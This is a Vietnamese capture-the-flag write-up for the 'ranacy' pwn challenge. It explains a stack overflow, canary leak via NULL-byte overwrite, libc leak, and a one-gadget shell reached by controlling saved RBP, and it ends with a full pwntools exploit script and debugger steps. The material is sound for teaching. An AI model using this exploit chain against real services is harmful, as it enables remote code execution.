# WRITEUP – RANACY
## Stack Buffer Overflow | Canary Leak | Libc Leak | One-Gadget

---

# 1. Tổng quan challenge

Challenge `ranacy` là một bài Binary Exploitation khai thác lỗi Stack-based Buffer Overflow.

Điểm đặc biệt của bài là chương trình có bật Stack Canary, vì vậy không thể đơn giản ghi đè return address rồi chuyển hướng thực thi.

Ta cần thực hiện lần lượt:

1. Leak Stack Canary.
2. Leak một địa chỉ bên trong libc.
3. Tính toán libc base.
4. Tìm one-gadget phù hợp trong libc.
5. Điều khiển saved RBP để thỏa mãn constraint của one-gadget.
6. Ghi đè saved RIP để chuyển luồng thực thi đến one-gadget.

Các kỹ thuật chính:

- Stack-based Buffer Overflow.
- Stack Canary Leak bằng NULL-byte overwrite.
- Information Leak qua chuỗi `%s`.
- Libc Address Leak.
- Tính toán libc base.
- One-Gadget RCE.
- Điều khiển saved RBP.
- Phân tích vùng nhớ RW bằng Pwndbg.

# 2. Phân tích binary

## 2.1. Kiểm tra cơ chế bảo vệ

Sử dụng:

```bash
checksec --file=ranacy
```

Cần chú ý các cơ chế:

- Canary: có.
- NX: kiểm tra để biết stack có thực thi được hay không.
- PIE: binary `ranacy` trong writeup sử dụng địa chỉ cố định, nên có thể sử dụng các địa chỉ như `0x404c40`.
- RELRO: không phải trọng tâm của phương pháp khai thác này.

Do binary có Canary nên nếu ghi đè Canary sai giá trị, chương trình sẽ phát hiện Stack Smashing và kết thúc.

## 2.2. Tìm hàm dễ bị lỗi

Liệt kê các hàm:

```bash
objdump -d -M intel ranacy
```

Hoặc:

```gdb
info functions
```

Tìm hàm `vuln`:

```gdb
disassemble vuln
```

Phần quan trọng trong stack frame:

```asm
push rbp
mov rbp, rsp
sub rsp, 0x120
```

Tiếp theo chương trình lấy địa chỉ buffer:

```asm
lea rax, [rbp-0x110]
```

Và gọi `read` với kích thước:

```asm
mov edx, 0x120
```

Tương đương về ý tưởng:

```c
char *buf = (char *)(rbp - 0x110);
read(0, buf, 0x120);
```

Buffer bắt đầu tại:

```text
rbp - 0x110
```

Nhưng chương trình cho phép ghi tối đa:

```text
0x120 bytes
```

Như vậy dữ liệu có thể vượt qua buffer, ghi đè Canary, saved RBP và saved RIP.

Đây là lỗi Stack-based Buffer Overflow.

## 2.3. Tính offset trên stack

Ta có:

```text
Buffer bắt đầu: rbp - 0x110
Canary:         rbp - 0x8
Saved RBP:      rbp
Saved RIP:      rbp + 0x8
```

Tính khoảng cách từ buffer:

Canary:

```text
0x110 - 0x8 = 0x108
```

Saved RBP:

```text
0x110
```

Saved RIP:

```text
0x110 + 0x8 = 0x118
```

Bảng offset:

| Thành phần | Offset từ buffer |
|---|---:|
| Buffer | `0x000` |
| Canary | `0x108` |
| Saved RBP | `0x110` |
| Saved RIP | `0x118` |

Đây là các offset quan trọng nhất của bài.

Có thể hình dung:

```text
Low address
    |
    v
+-----------------------+
| Buffer                |
|                       |
| 0x108 bytes           |
+-----------------------+
| Canary                | 0x108
+-----------------------+
| Saved RBP             | 0x110
+-----------------------+
| Saved RIP             | 0x118
+-----------------------+
    |
    v
High address
```

Lệnh GDB kiểm tra:

```gdb
b vuln
run
```

Sau khi dừng trong hàm:

```gdb
p/x $rbp
p/x $rsp
x/40gx $rbp-0x120
```

Có thể dùng:

```gdb
x/gx $rbp-0x8
x/gx $rbp
x/gx $rbp+8
```

để kiểm tra Canary, saved RBP và saved RIP.

# 3. Leak Stack Canary

## 3.1. Vấn đề của Stack Canary

Trên Linux x86-64, Canary thường có dạng:

```text
0x??????????????00
```

Byte thấp nhất là `0x00`.

Do hệ thống sử dụng Little Endian, khi lưu trong bộ nhớ, byte NULL này nằm ở địa chỉ thấp nhất của Canary.

Ví dụ:

```text
00 12 34 56 78 9a bc de
```

Nếu chương trình sử dụng `%s` để in dữ liệu, việc in sẽ dừng lại khi gặp byte NULL.

Nếu Canary còn nguyên vẹn, chương trình sẽ dừng in tại byte NULL đầu tiên của Canary.

Ta cần tìm cách vượt qua byte NULL đó.

## 3.2. Ý tưởng khai thác

Offset tới Canary là:

```text
0x108
```

Ta gửi:

```python
b'A' * 0x109
```

Tại sao lại là `0x109`?

- `0x108` byte đầu tiên lấp đầy buffer.
- Byte thứ `0x109` ghi đè byte NULL đầu tiên của Canary bằng ký tự `A`.

Ban đầu:

```text
00 12 34 56 78 9a bc de
```

Sau khi ghi đè:

```text
41 12 34 56 78 9a bc de
```

Trong đó:

```text
41 = 'A'
```

Khi chương trình in buffer bằng `%s`, nó không còn gặp NULL ở đầu Canary, vì vậy có thể in tiếp 7 byte còn lại.

Đây là kỹ thuật NULL-byte overwrite kết hợp với string over-read để leak Canary.

## 3.3. Code leak Canary

```python
# Loop 1: gửi dữ liệu để phá byte NULL của Canary

sla(b'Proceed to admin panel\n> ', b'1')

sa(
    b'Please enter some data:\n> ',
    b'A' * 0x109
)

# Loop 2: yêu cầu chương trình in dữ liệu

sla(b'Proceed to admin panel\n> ', b'2')

p.recvuntil(b'A' * 0x109)

canary = u64(b'\x00' + p.recv(7))

info("canary: " + hex(canary))
```

Giải thích:

```python
b'A' * 0x109
```

Ghi đè byte NULL đầu tiên của Canary.

```python
p.recvuntil(b'A' * 0x109)
```

Bỏ qua phần dữ liệu `A` mà chương trình đã in.

```python
p.recv(7)
```

Lấy 7 byte còn lại của Canary.

```python
b'\x00' + p.recv(7)
```

Khôi phục byte NULL ban đầu.

```python
u64(...)
```

Chuyển 8 byte thành số nguyên 64-bit theo Little Endian.

Canary sau khi leak được lưu trong biến:

```python
canary
```

Ở payload cuối, ta phải sử dụng lại chính xác giá trị này để không bị Stack Smashing.

## 3.4. Debug bằng GDB

Đặt breakpoint tại vị trí gọi `read`:

```gdb
b *0x401332
```

Sau khi gửi `A * 0x109`, kiểm tra:

```gdb
x/30bx $rbp-0x110
```

Hoặc:

```gdb
x/30gx $rbp-0x120
```

Kiểm tra Canary:

```gdb
x/gx $rbp-0x8
```

Ta cần xác nhận byte NULL đầu tiên đã bị ghi đè.

**Bài học:** Khi gặp chương trình in lại buffer bằng `%s`, hãy kiểm tra xem buffer có nằm trước Canary hay không. Nếu có thể ghi đè byte NULL đầu tiên của Canary, ta có khả năng leak 7 byte còn lại.

# 4. Leak libc

Sau khi lấy được Canary, bước tiếp theo là leak một địa chỉ thuộc libc.

## 4.1. Tìm hiểu marker trong chương trình

Trong writeup, tác giả sử dụng marker:

```python
p64(0x2020202020202020)
```

Giá trị:

```text
0x20
```

là mã ASCII của dấu cách.

Do đó:

```text
0x2020202020202020
```

là 8 byte dấu cách liên tiếp:

```text
        (8 spaces)
```

Marker này được sử dụng để xác định vị trí bắt đầu của dữ liệu leak sau vùng buffer.

Trong phần khởi tạo, writeup cho thấy chương trình sử dụng `memset` để đặt 8 byte có giá trị `0x20` tại vùng dữ liệu nằm sau buffer.

Ý tưởng tương đương:

```c
memset(marker, 0x20, 8);
```

Khi chương trình in buffer bằng `%s`, marker xuất hiện sau phần dữ liệu do ta gửi.

## 4.2. Gửi dữ liệu overflow

Ta gửi:

```python
b'A' * 0x120
```

Vì buffer bắt đầu tại `rbp-0x110`, dữ liệu này đi qua:

- Buffer.
- Canary.
- Saved RBP.
- Saved RIP.

Lưu ý: Ở giai đoạn này, mục tiêu là tạo điều kiện cho lần in dữ liệu tiếp theo để leak libc. Ta chưa sử dụng payload cuối để lấy shell.

Code:

```python
sla(b'Proceed to admin panel\n> ', b'1')

sa(
    b'Please enter some data:\n> ',
    b'A' * 0x120
)
```

## 4.3. Đọc dữ liệu sau marker

Chuyển sang menu in dữ liệu:

```python
sla(b'Proceed to admin panel\n> ', b'2')
```

Sau đó:

```python
p.recvuntil(p64(0x2020202020202020))
```

Lệnh này bỏ qua toàn bộ dữ liệu cho tới khi gặp 8 byte dấu cách liên tiếp.

Tiếp theo:

```python
libc_leak = u64(p.recvline()[:-1] + b'\x00\x00')
```

Giải thích:

- `recvline()` đọc phần dữ liệu sau marker cho tới newline.
- `[:-1]` bỏ byte newline cuối.
- `b'\x00\x00'` bổ sung hai byte NULL để đủ 8 byte.
- `u64()` chuyển dữ liệu thành địa chỉ 64-bit.

Kết quả được lưu trong:

```python
libc_leak
```

Đây là địa chỉ runtime nằm bên trong libc.

Lưu ý: Việc bổ sung hai byte NULL dựa trên giả định leak là địa chỉ canonical x86-64 có 6 byte thấp được truyền ra và dữ liệu nhận được có đúng độ dài như writeup. Nếu số byte thực tế khác, cần kiểm tra bằng `recv()` và GDB, không nên luôn mặc định `recvline()[:-1]` là đúng.

## 4.4. Debug quá trình leak

Đặt breakpoint tại vị trí gọi hàm in dữ liệu:

```gdb
b *0x40135d
```

Kiểm tra vùng buffer:

```gdb
x/s $rbp-0x110
```

Xem dữ liệu dưới dạng qword:

```gdb
x/40gx $rbp-0x110
```

Xem dữ liệu dưới dạng byte:

```gdb
x/80bx $rbp-0x110
```

Ta cần xác định:

1. Vị trí bắt đầu buffer.
2. Vị trí marker 8 dấu cách.
3. Dữ liệu nằm sau marker.
4. Địa chỉ leak có thuộc libc hay không.

**Bài học:** Khi chương trình in chuỗi bằng `%s`, hãy kiểm tra xem sau buffer có marker hoặc dữ liệu quan trọng nào không. Việc xác định đúng điểm bắt đầu của dữ liệu phía sau giúp lấy leak chính xác hơn.

# 5. Tính libc base

Sau khi có:

```python
libc_leak
```

ta cần tính địa chỉ bắt đầu của libc.

Công thức:

```text
libc_base = libc_leak - leak_offset
```

## 5.1. Xác định địa chỉ bị leak

Theo writeup, địa chỉ leak nằm tại vị trí return address bên trong:

```text
__libc_start_call_main
```

Địa chỉ bắt đầu hàm được lấy bằng pwntools:

```python
libc.sym['__libc_start_call_main']
```

Với libc đang sử dụng trong writeup:

```text
__libc_start_call_main = 0x29d10
```

Tuy nhiên, địa chỉ leak không phải đầu hàm mà nằm tại:

```text
0x29d90
```

Do đó phải tính thêm độ lệch bên trong hàm:

```text
0x29d90 - 0x29d10 = 0x80
```

## 5.2. Vì sao có `+0x80`?

Đây là displacement từ đầu hàm đến địa chỉ return address được leak.

Có thể kiểm tra bằng:

```bash
nm -an libc.so.6 | grep __libc_start_call_main
```

Sau đó disassemble vùng tương ứng:

```bash
objdump -d -M intel libc.so.6 \
--start-address=0x29d10 \
--stop-address=0x29dc0
```

Trong writeup, vị trí quan trọng là:

```asm
29d8e: call rax
29d90: mov edi, eax
```

Khi thực hiện lệnh `call rax`, CPU đẩy địa chỉ của instruction kế tiếp lên stack.

Địa chỉ instruction kế tiếp là:

```text
0x29d90
```

Vì vậy return address được tạo ra tại lệnh call này có offset:

```text
0x29d90
```

So với đầu hàm:

```text
0x29d10
```

Ta có:

```text
0x29d10 + 0x80 = 0x29d90
```

Đây là lý do writeup sử dụng:

```python
libc.address = libc_leak - 0x29d90
```

Hoặc viết linh hoạt hơn bằng pwntools:

```python
leak_offset = libc.sym['__libc_start_call_main'] + 0x80

libc.address = libc_leak - leak_offset
```

**Chú ý:** `+0x80` không phải giá trị cố định cho mọi libc. Khi đổi phiên bản libc, phải xác định lại đúng vị trí instruction và return address.

## 5.3. Kiểm tra kết quả

```python
info("libc leak: " + hex(libc_leak))
info("libc base: " + hex(libc.address))
```

Có thể kiểm tra ngược:

```python
assert libc.address + 0x29d90 == libc_leak
```

**Bài học:** Không được lấy offset của một hàm bất kỳ để trừ vào leak. Phải xác định leak thực sự là địa chỉ nào trong libc.

# 6. Tìm one-gadget

Sau khi tính được libc base, ta có thể sử dụng các gadget trong libc.

Một cách là xây dựng ROP chain với:

```text
pop rdi; ret
"/bin/sh"
system
```

Nhưng writeup lựa chọn one-gadget để đơn giản hóa payload.

## 6.1. Tìm one-gadget

Chạy:

```bash
one_gadget libc.so.6
```

Trong output có nhiều gadget.

Writeup chọn:

```text
0xebd3f execve("/bin/sh", rbp-0x50, [rbp-0x70])
```

Các constraint:

```text
address rbp-0x48 is writable

rax == NULL ||
{rax, r12, NULL} is a valid argv

[[rbp-0x70]] == NULL ||
[rbp-0x70] == NULL ||
[rbp-0x70] is a valid envp
```

## 6.2. Hiểu constraint

Gadget này sử dụng RBP để xác định vị trí của các tham số.

Các địa chỉ quan trọng:

```text
rbp - 0x48
rbp - 0x50
rbp - 0x70
```

Ý nghĩa:

- `rbp-0x48` phải là vùng ghi được.
- `rbp-0x50` được sử dụng làm địa chỉ argv.
- `rbp-0x70` được sử dụng làm địa chỉ envp.
- Các thanh ghi và dữ liệu bộ nhớ phải đáp ứng điều kiện tương ứng.

Như vậy, nếu chỉ ghi đè RIP để nhảy đến one-gadget mà không quan tâm RBP, gadget có thể thất bại.

Ta cần điều khiển saved RBP để khi gadget chạy, các địa chỉ tính từ RBP trở nên hợp lệ.

## 6.3. Kiểm tra gadget

Có thể disassemble:

```bash
objdump -d -M intel libc.so.6 \
--start-address=0xebd20 \
--stop-address=0xebd70
```

Hoặc sau khi tính libc base, kiểm tra trong GDB:

```gdb
x/30i LIBC_BASE+0xebd3f
```

Không nên chỉ tin vào danh sách one-gadget. Cần kiểm tra constraint và trạng thái thực tế khi gadget chạy.

# 7. Chọn saved RBP – rw_sec

Đây là phần quan trọng của bài.

## 7.1. Vì sao phải ghi đè saved RBP?

Payload cuối sẽ ghi đè:

```text
Canary
Saved RBP
Saved RIP
```

Saved RBP được đặt thành:

```python
rw_sec = 0x404c40
```

Lý do là one-gadget `0xebd3f` sử dụng nhiều địa chỉ tính tương đối từ RBP.

Ta cần đặt RBP đến một vị trí sao cho các địa chỉ này:

- Nằm trong vùng nhớ phù hợp.
- Có quyền ghi khi cần ghi.
- Có nội dung đáp ứng constraint NULL hoặc con trỏ hợp lệ.

## 7.2. Tìm vùng RW bằng vmmap

Trong Pwndbg:

```gdb
vmmap
```

Ở binary `ranacy`, vùng mapping quan trọng:

```text
Start       End         Perm
0x404000    0x405000    rw-p
```

Nghĩa là vùng nhớ từ `0x404000` đến `0x405000` có quyền đọc và ghi.

Writeup chọn:

```python
rw_sec = 0x404c40
```

Ta xác nhận:

```text
0x404000 <= 0x404c40 < 0x405000
```

Vậy `0x404c40` nằm trong mapping RW.

## 7.3. Tính các địa chỉ từ RBP

Đặt:

```text
RBP = 0x404c40
```

Tính:

```text
RBP - 0x48 = 0x404bf8
RBP - 0x50 = 0x404bf0
RBP - 0x70 = 0x404bd0
```

Bảng:

| Biểu thức | Địa chỉ |
|---|---:|
| RBP | `0x404c40` |
| RBP - 0x48 | `0x404bf8` |
| RBP - 0x50 | `0x404bf0` |
| RBP - 0x70 | `0x404bd0` |

Các địa chỉ đều nằm trong mapping:

```text
0x404000 - 0x405000
```

## 7.4. Tại sao lại là 0x404c40 mà không phải địa chỉ khác?

`0x404c40` không phải địa chỉ đặc biệt của CPU hay libc.

Đó là một địa chỉ được tác giả chọn trong vùng RW của binary.

Điều quan trọng không phải bản thân con số `0x404c40`, mà là các địa chỉ được tạo ra khi tính từ RBP:

```text
RBP - 0x48
RBP - 0x50
RBP - 0x70
```

phải thỏa mãn constraint.

Có thể chọn một địa chỉ RBP khác nếu nó cũng đáp ứng đầy đủ các điều kiện.

Không phải cứ chọn một địa chỉ lớn hơn `0x70` là được. Phải kiểm tra địa chỉ sau khi trừ offset có nằm trong mapping phù hợp hay không.

## 7.5. Kiểm tra nội dung bộ nhớ

Writeup kiểm tra:

```gdb
x/50gx 0x404c40
```

và thấy nhiều giá trị NULL.

Tuy nhiên, lệnh trên đọc từ `0x404c40` trở lên, trong khi các địa chỉ cần kiểm tra theo constraint lại thấp hơn RBP.

Vì vậy nên kiểm tra trực tiếp:

```gdb
x/gx 0x404bd0
x/gx 0x404bf0
x/gx 0x404bf8
```

Hoặc:

```gdb
x/40bx 0x404bd0
```

Kiểm tra quyền ghi:

```gdb
vmmap 0x404bf8
```

Đây là cách kiểm tra kỹ hơn để xác nhận các constraint.

**Bài học:** Khi sử dụng one-gadget, phải đọc constraint trước, sau đó mới chọn saved RBP. Không nên học thuộc địa chỉ `0x404c40` vì mỗi binary có layout khác nhau.

# 8. Ghi đè saved RBP và saved RIP

Khi đã có:

- Canary.
- Libc base.
- One-gadget offset.
- Địa chỉ RBP phù hợp.

Ta tạo payload cuối.

## 8.1. Tính địa chỉ one-gadget runtime

One-gadget có offset:

```text
0xebd3f
```

Đây là offset tương đối trong libc.

Địa chỉ thực tế khi chạy:

```python
one_gadget = libc.address + 0xebd3f
```

## 8.2. Tạo payload

```python
load = flat(
    b'\x00' * 0x108,
    canary,
    rw_sec,
    0xebd3f + libc.address
)
```

Giải thích từng phần:

| Thành phần | Ý nghĩa |
|---|---|
| `b'\x00' * 0x108` | Padding tới Canary |
| `canary` | Khôi phục Canary |
| `rw_sec` | Ghi đè saved RBP |
| `0xebd3f + libc.address` | Ghi đè saved RIP |

Sơ đồ:

```text
Buffer
    |
    v
+--------------------------+
| Padding: 0x108 bytes     |
+--------------------------+
| Canary                  |
+--------------------------+
| Saved RBP = 0x404c40    |
+--------------------------+
| Saved RIP = libc+0xebd3f|
+--------------------------+
```

## 8.3. Hiểu leave; ret

Trong hàm, phần epilogue có:

```asm
leave
ret
```

Tương đương:

```asm
leave:
    mov rsp, rbp
    pop rbp

ret:
    pop rip
```

Khi hàm kết thúc:

1. `leave` khôi phục stack pointer theo RBP của stack frame hiện tại.
2. `pop rbp` lấy giá trị saved RBP từ stack và nạp vào RBP.
3. `ret` lấy giá trị saved RIP và chuyển luồng thực thi đến địa chỉ đó.

Sau khi `ret`, one-gadget được thực thi với RBP mới.

Lưu ý: Việc ghi đè saved RBP ở đây chủ yếu nhằm điều khiển RBP để thỏa mãn constraint của one-gadget. Nó không tự động chuyển RSP sang vùng `.bss`.

# 9. Exploit script hoàn chỉnh

Dưới đây là bản rút gọn theo đúng phương pháp writeup:

```python
#!/usr/bin/env python3
from pwn import *

exe = ELF('./ranacy', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

context.binary = exe
context.log_level = 'info'

if args.REMOTE:
    p = remote('67.223.119.69', 5006)
else:
    p = process(exe.path)

# =================================
# 1. LEAK CANARY
# =================================

sla(b'Proceed to admin panel\n> ', b'1')

sa(
    b'Please enter some data:\n> ',
    b'A' * 0x109
)

sla(b'Proceed to admin panel\n> ', b'2')

p.recvuntil(b'A' * 0x109)

canary = u64(b'\x00' + p.recv(7))

log.info(f'Canary: {hex(canary)}')


# =================================
# 2. LEAK LIBC
# =================================

sla(b'Proceed to admin panel\n> ', b'1')

sa(
    b'Please enter some data:\n> ',
    b'A' * 0x120
)

sla(b'Proceed to admin panel\n> ', b'2')

p.recvuntil(p64(0x2020202020202020))

libc_leak = u64(
    p.recvline()[:-1] + b'\x00\x00'
)

log.info(f'Libc leak: {hex(libc_leak)}')


# =================================
# 3. CALCULATE LIBC BASE
# =================================

leak_offset = (
    libc.sym['__libc_start_call_main'] + 0x80
)

libc.address = libc_leak - leak_offset

log.info(f'Libc base: {hex(libc.address)}')


# =================================
# 4. SELECT ONE-GADGET AND RBP
# =================================

rw_sec = 0x404c40

one_gadget = libc.address + 0xebd3f

log.info(f'RBP: {hex(rw_sec)}')
log.info(f'One-gadget: {hex(one_gadget)}')


# =================================
# 5. FINAL PAYLOAD
# =================================

payload = flat(
    b'\x00' * 0x108,
    canary,
    rw_sec,
    one_gadget
)

sla(b'Proceed to admin panel\n> ', b'1')

sa(
    b'Please enter some data:\n> ',
    payload
)

p.interactive()
```

Trong script ban đầu còn có:

```python
pop_rdi = 0x2a3e5 + libc.address
```

Nhưng biến này không được sử dụng trong payload cuối. Vì vậy có thể bỏ đi.

# 10. Debug thực chiến bằng GDB/Pwndbg

Đây là phần rất quan trọng để hiểu exploit chứ không chỉ chạy được script.

## 10.1. Breakpoint tại read

```gdb
b *0x401332
```

Mục đích:

- Kiểm tra input đi vào buffer.
- Kiểm tra offset.
- Quan sát Canary bị ghi đè như thế nào.

Sau khi chương trình dừng:

```gdb
p/x $rbp
p/x $rsp
x/40gx $rbp-0x120
```

## 10.2. Breakpoint tại printf

```gdb
b *0x40135d
```

Mục đích:

- Quan sát buffer được in.
- Tìm marker.
- Xác định dữ liệu phía sau marker.
- Kiểm tra dữ liệu leak.

Lệnh:

```gdb
x/s $rbp-0x110
x/40gx $rbp-0x110
x/80bx $rbp-0x110
```

## 10.3. Breakpoint tại leave

```gdb
b *0x4013b8
```

Mục đích:

- Kiểm tra Canary.
- Kiểm tra saved RBP.
- Kiểm tra saved RIP.
- Quan sát quá trình kết thúc hàm.

Dùng:

```gdb
x/gx $rbp-0x8
x/gx $rbp
x/gx $rbp+8
```

Ta cần xác nhận:

```text
Canary   = giá trị đã leak
Saved RBP = 0x404c40
Saved RIP = libc.address + 0xebd3f
```

Sau đó dùng:

```gdb
si
```

để thực thi từng instruction.

Quan sát:

```gdb
info registers
```

Đặc biệt là:

```text
RBP
RSP
RIP
RAX
R12
```

Khi vào one-gadget, cần kiểm tra các constraint thực tế.

# 11. Những lệnh Pwndbg quan trọng

## Kiểm tra binary

```gdb
checksec
info functions
info files
disassemble vuln
```

## Breakpoint

```gdb
b vuln
b *0x401332
b *0x40135d
b *0x4013b8
```

## Stack và register

```gdb
info registers
p/x $rbp
p/x $rsp
p/x $rip
```

```gdb
x/30gx $rsp
x/30gx $rbp-0x120
telescope $rsp
```

## Canary

```gdb
canary
x/gx $rbp-0x8
```

## Bộ nhớ

```gdb
x/40bx ADDRESS
x/20gx ADDRESS
x/s ADDRESS
x/20i ADDRESS
```

## Mapping

```gdb
vmmap
vmmap 0x404c40
info proc mappings
```

## Điều khiển thực thi

```gdb
ni
si
next
step
finish
continue
```

# 12. Các dấu hiệu nhận biết challenge tương tự

| Dấu hiệu | Hướng phân tích |
|---|---|
| `read()` nhận nhiều byte hơn buffer | Kiểm tra Stack Buffer Overflow |
| Buffer được in bằng `%s` | Kiểm tra string over-read |
| Canary nằm ngay sau buffer | Thử NULL-byte overwrite để leak |
| Có dữ liệu marker sau buffer | Dùng marker để xác định vị trí leak |
| Có địa chỉ libc xuất hiện trong output | Tính libc base |
| Leak nằm trong một hàm libc | Tìm chính xác offset trong hàm |
| Có libc base | Kiểm tra one-gadget và ROP |
| One-gadget dùng `rbp-offset` | Cần điều khiển saved RBP |
| Có vùng mapping `rw-p` | Kiểm tra khả năng dùng làm vùng dữ liệu |
| Có `leave; ret` | Kiểm tra khả năng điều khiển RBP và RIP |

# 13. Những lỗi thường gặp

### Lỗi 1: Leak Canary sai

Nguyên nhân:

- Gửi sai offset.
- Quên thêm byte NULL khi khôi phục.
- Đọc thiếu hoặc thừa byte.

### Lỗi 2: Libc base sai

Nguyên nhân:

- Nhầm địa chỉ đầu hàm với return address.
- Trừ sai offset.
- Dùng libc khác phiên bản.

### Lỗi 3: One-gadget không chạy

Nguyên nhân:

- Không thỏa mãn constraint.
- RBP không phù hợp.
- Thanh ghi cần NULL nhưng đang có giá trị khác.
- Vùng nhớ gadget cần không có quyền ghi.
- Dữ liệu tại các địa chỉ gadget truy cập không hợp lệ.

### Lỗi 4: Chọn rw_sec sai

Nguyên nhân:

- Chỉ nhìn thấy vùng RW mà không tính các địa chỉ tương đối từ RBP.
- Không kiểm tra nội dung bộ nhớ.
- Không kiểm tra tất cả constraint.

### Lỗi 5: Local chạy, remote không chạy

Nguyên nhân:

- Libc không đồng bộ.
- Loader khác.
- Offset leak hoặc one-gadget không đúng với libc server.
- Layout runtime khác.

# 14. Tổng kết kỹ thuật

| Giai đoạn | Kỹ thuật | Giá trị trong bài |
|---|---|---|
| Overflow | Stack Buffer Overflow | `read(..., 0x120)` |
| Canary leak | NULL-byte overwrite | `0x109` byte |
| Canary offset | Stack layout | `0x108` |
| Libc leak | `%s` over-read + marker | 8 dấu cách |
| Libc offset | Return address trong libc | `0x29d10 + 0x80` |
| Libc base | Leak trừ offset | `libc_leak - 0x29d90` |
| One-gadget | `execve("/bin/sh",...)` | `0xebd3f` |
| Saved RBP | Điều khiển constraint | `0x404c40` |
| Saved RIP | One-gadget runtime | `libc.address + 0xebd3f` |

# 15. Bài học rút ra

1. Khi thấy `read()` lớn hơn buffer, phải tính chính xác offset tới Canary, saved RBP và saved RIP.

2. Khi chương trình in buffer bằng `%s`, hãy kiểm tra khả năng leak dữ liệu phía sau buffer.

3. Canary có byte NULL đầu tiên là một đặc điểm quan trọng. Nếu ghi đè được byte này, có thể leak 7 byte còn lại.

4. Khi leak libc, phải xác định chính xác địa chỉ nào đã bị leak. Không được mặc định đó là đầu hàm.

5. One-gadget giúp rút gọn ROP chain, nhưng phải đọc constraint trước khi sử dụng.

6. Saved RBP có thể được điều khiển để đáp ứng các điều kiện của one-gadget.

7. `rw_sec` không phải địa chỉ cố định cho mọi bài. Phải chọn dựa trên mapping và các địa chỉ mà gadget truy cập.

8. GDB/Pwndbg là công cụ để xác minh từng bước: leak, offset, register, stack và memory mapping.

**Điểm cốt lõi của ranacy:** Không chỉ biết overflow để ghi đè RIP, mà phải kết hợp information leak để vượt qua Canary, tính libc base, sau đó đọc constraint của one-gadget và điều khiển saved RBP để hoàn thành khai thác.
